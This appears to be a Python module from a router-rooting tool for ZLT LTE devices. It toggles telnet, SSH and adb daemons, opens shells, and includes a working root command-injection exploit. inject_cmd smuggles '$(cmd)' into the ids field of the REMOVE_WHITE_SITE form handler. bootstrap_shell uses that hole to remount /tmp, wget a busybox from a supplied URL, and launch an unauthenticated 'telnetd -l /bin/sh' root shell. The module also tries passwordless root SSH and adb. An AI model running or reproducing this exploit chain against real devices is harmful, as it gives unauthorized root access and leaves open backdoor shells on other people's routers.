"""Shell access to the device: enable the on-box daemons, then connect.

Two layers, matching what the router's own web UI does and then going past it:

* :func:`read_secure` / :func:`set_secure` drive ``goformId=TZ_CMD_SECURE_LOGIN``
  with the ``telnetdEnable`` / ``dropbearEnable`` / ``adbEnable`` fields. This is
  exactly what service.js does (getSysService / setSysService); it is the
  fallback and the only switch the firmware exposes.
* :func:`enable_shell` adds what the UI does not: after flipping the flag it
  probes the TCP port, and if the daemon did not come up it reports
  ``needs_reboot`` so the caller can offer a reboot (the init script that
  starts telnetd reads the flag at boot on some builds).

:class:`TelnetShell` is a tiny raw-socket telnet client (no telnetlib; that is
removed in 3.13). It refuses all IAC negotiation, walks past an optional
``login:`` prompt, then runs commands and returns their output. SSH uses
paramiko only when it is installed.
"""

from __future__ import annotations

import re
import socket
import time
from typing import Dict, Optional

from .client import ZltClient

SECURE_GOFORM = "TZ_CMD_SECURE_LOGIN"
# Real ports on this firmware (verified live 2026-11-30):
#   - stock busybox telnetd: 4719 (started by /sbin/start_telnetd.sh)
#   - dropbear ssh:          8357
#   - the app's BUNDLED busybox telnetd: 23
#   - adbd:                  5555
# Earlier sessions probed only 23/22 and wrongly concluded the shell was
# "patched out". Probe the real ports, preferring our bundled telnetd on 23.
TELNET_PORTS = (23, 4719)
SSH_PORTS = (8357, 22)
TELNET_PORT = 23          # bundled busybox telnetd (preferred)
STOCK_TELNET_PORT = 4719  # vendor telnetd
SSH_PORT = 8357           # dropbear
ADB_PORT = 5555
ADB_PORTS = (5555,)       # adbd: passwordless root (no TZ login, no old-dropbear kex)


# -- device daemon switches (the service.js path) --------------------------

def read_secure(client: ZltClient) -> Dict[str, bool]:
    """Current telnet/ssh/adb daemon flags (cmd group getSysService uses)."""
    d = client.get("telnetd_enable", "dropbear_enable", "adbd_enable", multi=True)
    if not isinstance(d, dict):
        d = {}
    yn = lambda k: str(d.get(k, "")).strip().lower() == "y"  # noqa: E731
    return {"telnet": yn("telnetd_enable"),
            "ssh": yn("dropbear_enable"),
            "adb": yn("adbd_enable")}


def set_secure(
    client: ZltClient,
    *,
    telnet: Optional[bool] = None,
    ssh: Optional[bool] = None,
    adb: Optional[bool] = None,
) -> Dict:
    """Write the daemon flags. Unspecified axes keep their current value.

    Mirrors setSysService: goformId=TZ_CMD_SECURE_LOGIN with telnetdEnable /
    dropbearEnable / adbEnable set to 'y'/'n'.
    """
    cur = read_secure(client)
    want = {
        "telnet": cur["telnet"] if telnet is None else telnet,
        "ssh": cur["ssh"] if ssh is None else ssh,
        "adb": cur["adb"] if adb is None else adb,
    }
    yn = lambda b: "y" if b else "n"  # noqa: E731
    return client.post(
        SECURE_GOFORM,
        telnetdEnable=yn(want["telnet"]),
        dropbearEnable=yn(want["ssh"]),
        adbEnable=yn(want["adb"]),
    )


def first_open(host: str, ports, timeout: float = 2.0,
               source_ip: Optional[str] = None) -> Optional[int]:
    """Return the first reachable port from `ports`, or None."""
    for p in ports:
        if probe_port(host, p, timeout=timeout, source_ip=source_ip):
            return p
    return None


def probe_port(host: str, port: int, timeout: float = 2.0,
               source_ip: Optional[str] = None) -> bool:
    # source_ip pins the egress interface, so a second unit that shares
    # 192.168.1.1 over USB-RNDIS is probed on its own link, not the Wi-Fi one.
    src = (source_ip, 0) if source_ip else None
    try:
        s = socket.create_connection((host, port), timeout=timeout,
                                     source_address=src)
        s.close()
        return True
    except OSError:
        return False


def enable_shell(
    client: ZltClient,
    host: str,
    *,
    ssh: bool = False,
    wait: float = 8.0,
) -> Dict:
    """Enable telnet (and optionally SSH), then wait for the port to open.

    Returns a status dict::

        {"flagged": bool,       # the goform write succeeded
         "telnet_open": bool,   # port 23 reachable now
         "ssh_open": bool,      # port 22 reachable now
         "needs_reboot": bool,  # flagged but no port came up -> offer reboot
         "transport": "telnet"|"ssh"|None,
         "error": str}
    """
    out = {"flagged": False, "telnet_open": False, "ssh_open": False,
           "telnet_port": None, "ssh_port": None,
           "needs_reboot": False, "transport": None, "error": ""}
    try:
        set_secure(client, telnet=True, ssh=True if ssh else None)
        out["flagged"] = True
    except Exception as e:  # noqa: BLE001
        out["error"] = f"enable failed: {e}"
        return out

    deadline = time.time() + wait
    while time.time() < deadline:
        if not out["telnet_open"]:
            p = first_open(host, TELNET_PORTS)
            if p:
                out["telnet_open"], out["telnet_port"] = True, p
        if ssh and not out["ssh_open"]:
            p = first_open(host, SSH_PORTS)
            if p:
                out["ssh_open"], out["ssh_port"] = True, p
        if out["telnet_open"] or (ssh and out["ssh_open"]):
            break
        time.sleep(1.0)

    if out["ssh_open"]:
        out["transport"] = "ssh"
    elif out["telnet_open"]:
        out["transport"] = "telnet"
    else:
        out["needs_reboot"] = True
    return out


def enable_adb(client: ZltClient, host: str, *, wait: float = 8.0) -> Dict:
    """Flag adbEnable=y, then wait for port 5555.

    adbd is the passwordless-root keystone: unlike telnetd (TZ login) and the old
    dropbear, adbd on these headless units runs as root with auth effectively off.
    Like the other daemons the flag may only take effect on reboot, so a caller
    that gets needs_reboot should offer REBOOT_DEVICE.
    """
    out = {"flagged": False, "adb_open": False, "adb_port": None,
           "needs_reboot": False, "transport": None, "error": ""}
    try:
        set_secure(client, adb=True)
        out["flagged"] = True
    except Exception as e:  # noqa: BLE001
        out["error"] = f"enable failed: {e}"
        return out
    deadline = time.time() + wait
    while time.time() < deadline:
        p = first_open(host, ADB_PORTS)
        if p:
            out["adb_open"], out["adb_port"], out["transport"] = True, p, "adb"
            break
        time.sleep(1.0)
    if not out["adb_open"]:
        out["needs_reboot"] = True
    return out


def reboot(client: ZltClient) -> Dict:
    """goformId=REBOOT_DEVICE - needed when a flagged daemon only starts at boot."""
    return client.post("REBOOT_DEVICE")


INJECT_GOFORM = "REMOVE_WHITE_SITE"


def inject_cmd(client: ZltClient, cmd: str) -> Dict:
    """Run one shell command as root through goformId=REMOVE_WHITE_SITE.

    The whitelist-delete handler pastes its ``ids`` field into a shell command,
    so ``ids="1 $(cmd)"`` executes cmd as root. It needs a web login but no
    prior shell, which makes it the only exec lever on a build that ships no
    daemon of its own (see SPEC "box2 dropbear").
    """
    if not cmd or not cmd.strip():
        raise ValueError("no command given")
    return client.post(INJECT_GOFORM, ids="1 $(%s)" % cmd.strip())


def bootstrap_shell(client: ZltClient, host: str, *, busybox_url: str = "",
                    port: int = TELNET_PORT, ssh_port: int = SSH_PORT,
                    source_ip: Optional[str] = None,
                    wait: float = 15.0) -> Dict:
    """Start a root daemon by injection only, then wait for its port.

    Ladder, cheapest and least invasive first:

    1. the unit's own daemons, for a build that ships one (the DEMO build has
       /usr/sbin/dropbear with host keys, but no telnetd binary);
    2. the unit's own busybox telnetd applet, where busybox has it;
    3. a downloaded busybox, only when the caller serves one.

    A download needs /tmp executable, and the injected command runs on a build
    whose /tmp is noexec, so the remount happens right before that step rather
    than up front.

    `busybox_url` is where the caller serves its bundled busybox. Everything is
    unhardcoded: unit, download source and ports all come from the caller.

    Returns {"ok", "steps", "telnet_open", "ssh_open", "transport", "error"}.
    """
    out = {"ok": False, "steps": [], "telnet_open": False, "ssh_open": False,
           "transport": None, "error": ""}

    def done(port_open: bool, transport: str) -> Dict:
        out.update(ok=port_open, transport=transport if port_open else None)
        return out

    def wait_any(t: float) -> bool:
        end = time.time() + t
        while time.time() < end:
            if probe_port(host, port, timeout=1.5, source_ip=source_ip):
                out["telnet_open"] = True
                return True
            if probe_port(host, ssh_port, timeout=1.5, source_ip=source_ip):
                out["ssh_open"] = True
                return True
            time.sleep(0.5)
        return False

    # 0. A daemon may already be listening (another caller bootstrapped it, or
    #    the unit's own boot hook started it), in which case pay for nothing.
    if (probe_port(host, port, timeout=1.5, source_ip=source_ip)
            or probe_port(host, ssh_port, timeout=1.5, source_ip=source_ip)):
        if wait_any(1.0):
            return done(True, "ssh" if out["ssh_open"] else "telnet")

    # 1. The unit's own ssh daemon. dropbear daemonizes, so this is one short
    #    command and no download, which is what the DEMO build can afford.
    for db in ("/usr/sbin/dropbear", "/dropbear"):
        keys = "-r /etc/dropbear/dropbear_rsa_host_key -r /etc/dropbear/dropbear_dss_host_key"
        try:
            inject_cmd(client, "[ -x %s ] && %s -p %d %s" % (db, db, ssh_port, keys))
            out["steps"].append("native-dropbear")
        except Exception:  # noqa: BLE001 - absent binary is not an error here
            continue
        if wait_any(max(4.0, wait / 2)):
            return done(True, "ssh" if out["ssh_open"] else "telnet")

    # 2. The unit's own busybox telnetd applet, where the build keeps it.
    try:
        inject_cmd(client, "busybox telnetd -l /bin/sh -p %d" % port)
        out["steps"].append("own-busybox")
    except Exception as e:  # noqa: BLE001
        out["error"] = "injection failed: %s" % e
        return out
    if wait_any(max(4.0, wait / 2)):
        return done(True, "ssh" if out["ssh_open"] else "telnet")

    # 3. A busybox we serve. /tmp is noexec on the DEMO build, so unclamp it
    #    first; the injected handler can bounce the link, so this is last.
    if busybox_url:
        dest = "/tmp/busybox"
        fetch = ("busybox wget -q '%s' -O %s || wget -q '%s' -O %s"
                 % (busybox_url, dest, busybox_url, dest))
        try:
            inject_cmd(client, "mount -o remount,exec,suid /tmp")
            out["steps"].append("tmp-exec")
            inject_cmd(client, fetch + " && chmod +x " + dest)
            out["steps"].append("fetch-busybox")
            inject_cmd(client, "%s telnetd -l /bin/sh -p %d" % (dest, port))
            out["steps"].append("bundled-telnetd")
        except Exception as e:  # noqa: BLE001
            out["error"] = "injection failed: %s" % e
            return out
        if wait_any(wait):
            return done(True, "ssh" if out["ssh_open"] else "telnet")

    out["error"] = "no daemon came up (telnet %d / ssh %d)" % (port, ssh_port)
    return out


def inject_at(client: ZltClient, at_command: str) -> Dict:
    """The injection channel: goformId=send_at_tools, url=<AT command>.

    This is the FALLBACK, not the primary path. Field engineers start telnetd
    live by pushing an engineering AT command through this passthrough, which
    avoids a reboot but races the firmware and is not reliable - which is why
    the reliable path above (flag + reboot) is preferred.

    The exact AT string that starts the shell is firmware-specific and is not
    statically recoverable from the web UI; per SPEC it needs a USB capture of
    the vendor tool. So this takes the command as an argument rather than
    guessing one and firing it at the modem.
    """
    if not at_command or not at_command.strip():
        raise ValueError("no AT command given (needs a USB capture; see SPEC)")
    return client.post("send_at_tools", url=at_command.strip())


def inject_start(client: ZltClient, host: str, at_command: str, *,
                 want_ssh: bool = False, wait: float = 8.0) -> Dict:
    """Fallback live-enable: set the flag, inject the AT start command, probe."""
    out = {"telnet_open": False, "ssh_open": False, "transport": None, "error": ""}
    try:
        set_secure(client, telnet=True, ssh=True if want_ssh else None)
        inject_at(client, at_command)
    except Exception as e:  # noqa: BLE001
        out["error"] = f"inject failed: {e}"
        return out
    import time as _t
    deadline = _t.time() + wait
    while _t.time() < deadline:
        if probe_port(host, TELNET_PORT):
            out["telnet_open"] = True
        if want_ssh and probe_port(host, SSH_PORT):
            out["ssh_open"] = True
        if out["telnet_open"] or out["ssh_open"]:
            break
        _t.sleep(1)
    out["transport"] = ("ssh" if out["ssh_open"] else
                        "telnet" if out["telnet_open"] else None)
    if not out["transport"]:
        out["error"] = "injection did not bring the daemon up (expected; use reboot)"
    return out


def reboot_apply(client: ZltClient, host: str, *, want_ssh: bool = False,
                 wait: float = 150.0) -> Dict:
    """The reliable, no-injection enable path.

    Engineers start telnetd *live* by injecting into a command path; that races
    the firmware and is flaky. Instead we set the persisted flag the official
    way (TZ_CMD_SECURE_LOGIN) and reboot: the boot init reads the flag and
    starts the daemon deterministically every time. We then wait for the port.

    Returns {"telnet_open","ssh_open","transport","error"}.
    """
    out = {"telnet_open": False, "ssh_open": False, "transport": None, "error": ""}
    try:
        set_secure(client, telnet=True, ssh=True if want_ssh else None)
    except Exception as e:  # noqa: BLE001
        out["error"] = f"enable failed: {e}"
        return out
    try:
        reboot(client)
    except Exception:  # noqa: BLE001
        # REBOOT_DEVICE tears down the HTTP connection mid-response
        # (RemoteDisconnected / ConnectionError); that means the reboot started,
        # not that it failed. Proceed to wait for the daemon.
        pass
    import time as _t
    _t.sleep(25)  # device is going down; don't hammer it
    deadline = _t.time() + wait
    while _t.time() < deadline:
        if probe_port(host, TELNET_PORT, timeout=2):
            out["telnet_open"] = True
        if want_ssh and probe_port(host, SSH_PORT, timeout=2):
            out["ssh_open"] = True
        if out["telnet_open"] or out["ssh_open"]:
            break
        _t.sleep(4)
    out["transport"] = ("ssh" if out["ssh_open"] else
                        "telnet" if out["telnet_open"] else None)
    if not out["transport"]:
        out["error"] = "daemon still not listening after reboot"
    return out


# -- telnet transport ------------------------------------------------------

_IAC, _DONT, _DO, _WONT, _WILL, _SB, _SE = 255, 254, 253, 252, 251, 250, 240

_ANSI_CSI = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]")
_ANSI_OSC = re.compile(r"\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)")


def _strip_ansi(s: str) -> str:
    return _ANSI_OSC.sub("", _ANSI_CSI.sub("", s))


def _ends_with_prompt(buf: bytearray) -> bool:
    """True if the tail looks like a returned busybox shell prompt (``# `` / ``$ ``)."""
    s = _strip_ansi(bytes(buf[-96:]).decode("utf-8", "replace"))
    return bool(re.search(r"[#$] $", s)) or s.endswith("# ") or s.endswith("$ ")


def _clean_telnet_output(raw: str, cmd: str) -> str:
    """Return only the command's output: drop ANSI colour, the echoed command
    (which the shell echoes back, possibly wrapped across lines by the pty), and
    the trailing ``<path> # `` prompt. Busybox variants differ in colour and
    prompt (box 1 was plain, box 2 prints ``\\x1b[1;34m..\\x1b[m`` and a long
    ``/mnt/userdata/etc_rw/nv #`` prompt); without this every reading is polluted.
    """
    text = _strip_ansi(raw).replace("\r", "")
    # drop the trailing shell prompt (``<path> # `` / ``$ ``); the trailing
    # space is required so a data line ending in a bare ``#`` is not eaten.
    text = re.sub(r"\n?[^\n]*[#$] +$", "", text)
    # drop the echoed command: walk cmd char-by-char, skipping any whitespace
    # the pty inserted (line wraps show up as stray newlines inside the echo).
    i, matched = 0, True
    n = len(text)
    while i < n and text[i] in " \t\n":
        i += 1
    for ch in cmd.strip():
        if ch in " \t":
            continue
        while i < n and text[i] in " \t\n":
            i += 1
        if i < n and text[i] == ch:
            i += 1
        else:
            matched = False
            break
    if matched:
        while i < n and text[i] in " \t\n":
            i += 1
        text = text[i:]
    return text.strip("\n")


class TelnetShell:
    """Minimal line-oriented telnet shell. Refuses all option negotiation."""

    def __init__(self, host: str, port: int = TELNET_PORT, timeout: float = 6.0,
                 source_ip: Optional[str] = None):
        self.host, self.port, self.timeout = host, port, timeout
        # source_ip pins the egress interface - needed when a second unit over
        # USB-RNDIS shares 192.168.1.1 with the Wi-Fi unit (bind to the RNDIS IP).
        self.source_ip = source_ip
        self.sock: Optional[socket.socket] = None

    def connect(self, username: str = "root", password: str = "") -> str:
        src = (self.source_ip, 0) if self.source_ip else None
        self.sock = socket.create_connection((self.host, self.port), self.timeout,
                                             source_address=src)
        self.sock.settimeout(self.timeout)
        banner = self._read(1.5)
        low = banner.lower()
        if "login:" in low or "username:" in low:
            self._write(username + "\n")
            time.sleep(0.3)
            p = self._read(1.5)
            if "password:" in p.lower():
                self._write(password + "\n")
                time.sleep(0.4)
                banner = self._read(1.5)
            else:
                banner = p
        return banner

    def exec(self, cmd: str, settle: float = 0.6) -> str:
        """Run one command; return as soon as the shell prompt returns.

        Prompt-aware so a fast command costs ~50ms instead of always paying a
        fixed idle wait. Falls back to an idle-based stop (``settle`` + grace)
        when no prompt is seen, e.g. a command that is still streaming output.
        """
        if not self.sock:
            raise RuntimeError("not connected")
        self._write(cmd.rstrip("\n") + "\n")
        hard = time.time() + 12.0
        idle = max(0.25, settle)
        last = time.time()
        chunks = bytearray()
        self.sock.settimeout(0.2)
        while time.time() < hard:
            try:
                b = self.sock.recv(4096)
            except socket.timeout:
                if chunks and _ends_with_prompt(chunks):
                    break
                if time.time() - last > idle:
                    break
                continue
            if not b:
                break
            chunks += b
            last = time.time()
            if _ends_with_prompt(chunks):
                break
        return _clean_telnet_output(self._strip_iac(chunks), cmd.rstrip("\n"))

    def close(self) -> None:
        try:
            if self.sock:
                self.sock.close()
        finally:
            self.sock = None

    # -- internals --
    def _write(self, s: str) -> None:
        assert self.sock
        self.sock.sendall(s.encode("utf-8", "replace"))

    def _read(self, idle: float) -> str:
        """Read until no new bytes arrive for `idle` seconds; strip IAC."""
        assert self.sock
        self.sock.settimeout(idle)
        chunks = bytearray()
        while True:
            try:
                b = self.sock.recv(4096)
            except socket.timeout:
                break
            if not b:
                break
            chunks += b
        return self._strip_iac(chunks)

    def _strip_iac(self, data: bytearray) -> str:
        out, i, n = bytearray(), 0, len(data)
        while i < n:
            c = data[i]
            if c == _IAC and i + 1 < n:
                cmd = data[i + 1]
                if cmd in (_DO, _DONT, _WILL, _WONT) and i + 2 < n:
                    # Refuse everything: DO->WONT, WILL->DONT.
                    opt = data[i + 2]
                    resp = _WONT if cmd in (_DO, _DONT) else _DONT
                    try:
                        self.sock.sendall(bytes([_IAC, resp, opt]))  # type: ignore
                    except OSError:
                        pass
                    i += 3
                    continue
                if cmd == _SB:  # subnegotiation: skip to IAC SE
                    j = data.find(bytes([_IAC, _SE]), i)
                    i = (j + 2) if j >= 0 else n
                    continue
                i += 2
                continue
            out.append(c)
            i += 1
        return out.decode("utf-8", "replace")


def open_shell(host: str, transport: str = "telnet", *, password: str = "",
               username: str = "root", source_ip: Optional[str] = None):
    """Factory: return a connected shell object for telnet or ssh.

    SSH needs paramiko (optional). Telnet needs nothing. Raises on failure.
    `source_ip` pins the egress interface so a second unit sharing 192.168.1.1
    over another link is reached on its own interface.
    """
    if transport == "adb":
        from . import adb  # local, dependency-free
        port = first_open(host, ADB_PORTS, source_ip=source_ip) or ADB_PORT
        return adb.AdbShell(host, port=port)
    if transport == "ssh":
        # connect_ssh re-enables the old dropbear's legacy algorithms; the plain
        # paramiko.SSHClient path failed live on 8357 with "no acceptable kex".
        return connect_ssh(host, username=username, password=password,
                           source_ip=source_ip)
    port = first_open(host, TELNET_PORTS, source_ip=source_ip) or TELNET_PORT
    t = TelnetShell(host, port=port, source_ip=source_ip)
    t.connect(username=username, password=password)
    return t


# -- ssh transport (legacy dropbear) ---------------------------------------

# The S20 family ships dropbear v2016.x, which offers only legacy SHA-1 kex,
# ssh-rsa host keys, CBC ciphers and hmac-sha1 - all blocked by modern paramiko.
LEGACY_KEX = ("diffie-hellman-group14-sha1", "diffie-hellman-group-exchange-sha1",
              "diffie-hellman-group1-sha1")
LEGACY_HOSTKEYS = ("ssh-rsa", "ssh-dss")
LEGACY_CIPHERS = ("aes128-ctr", "aes128-cbc", "3des-cbc")
LEGACY_DIGESTS = ("hmac-sha1", "hmac-sha2-256")


def _prefer_legacy(t) -> None:
    """Prepend each legacy algorithm ONE AT A TIME.

    paramiko's setter validates the whole list and raises on any name it does
    not implement, which would wipe the attempt; doing them individually keeps
    whichever names this paramiko build actually supports (same trick as the
    GUI's /ws/ssh bridge, which was the fix for "no acceptable kex" on 8357).
    """
    try:
        so = t.get_security_options()
    except Exception:  # noqa: BLE001
        return
    for attr, names in (("kex", LEGACY_KEX), ("key_types", LEGACY_HOSTKEYS),
                        ("ciphers", LEGACY_CIPHERS), ("digests", LEGACY_DIGESTS)):
        for n in reversed(names):
            try:
                cur = list(getattr(so, attr))
                if n not in cur:
                    setattr(so, attr, tuple([n] + cur))
            except Exception:  # noqa: BLE001
                pass


class _TransportShell:
    """exec() over one paramiko Transport, for the old dropbear."""

    def __init__(self, transport):
        self.t = transport

    def exec(self, cmd: str, settle: float = 0.0) -> str:
        ch = self.t.open_session(timeout=8)
        try:
            ch.exec_command(cmd)
            out = bytearray()
            deadline = time.time() + 12.0
            while time.time() < deadline:
                try:
                    b = ch.recv(65535)
                except socket.timeout:
                    break
                if not b:
                    break
                out += b
            return out.decode("utf-8", "replace")
        finally:
            try:
                ch.close()
            except Exception:  # noqa: BLE001
                pass

    def close(self) -> None:
        try:
            self.t.close()
        except Exception:  # noqa: BLE001
            pass


def connect_ssh(host: str, *, port: Optional[int] = None, username: str = "root",
                password: str = "", timeout: float = 8.0,
                source_ip: Optional[str] = None):
    """Connect to the device's dropbear with legacy algorithms re-enabled.

    Works on box1/box2 (stock dropbear, 8357) and on a stripped unit's native
    /dropbear once `dropbear_enable=y` starts it - no payload needed. Headless
    units usually allow passwordless root, so none-auth is tried first.
    Raises on failure. Needs paramiko (optional dependency).
    """
    import paramiko  # optional dependency

    port = port or first_open(host, SSH_PORTS) or SSH_PORT
    src = (source_ip, 0) if source_ip else None
    sock = socket.create_connection((host, port), timeout, source_address=src)
    try:
        t = paramiko.Transport(sock, disabled_algorithms={})
    except TypeError:  # very old paramiko: no disabled_algorithms kw
        t = paramiko.Transport(sock)
    _prefer_legacy(t)
    t.start_client(timeout=timeout)
    authed = False
    try:
        t.auth_none(username)
        authed = True
    except Exception:  # noqa: BLE001 - server wants a password
        if password:
            t.auth_password(username, password)
            authed = True
    if not authed:
        t.close()
        raise RuntimeError("ssh auth failed (pass --shell-pass)")
    return _TransportShell(t)


class _ParamikoShell:
    """exec_command wrapper so SSH and telnet share one interface."""

    def __init__(self, cli):
        self.cli = cli

    def exec(self, cmd: str, settle: float = 0.0) -> str:
        _in, out, err = self.cli.exec_command(cmd, timeout=8)
        return (out.read() + err.read()).decode("utf-8", "replace")

    def close(self) -> None:
        try:
            self.cli.close()
        except Exception:  # noqa: BLE001
            pass
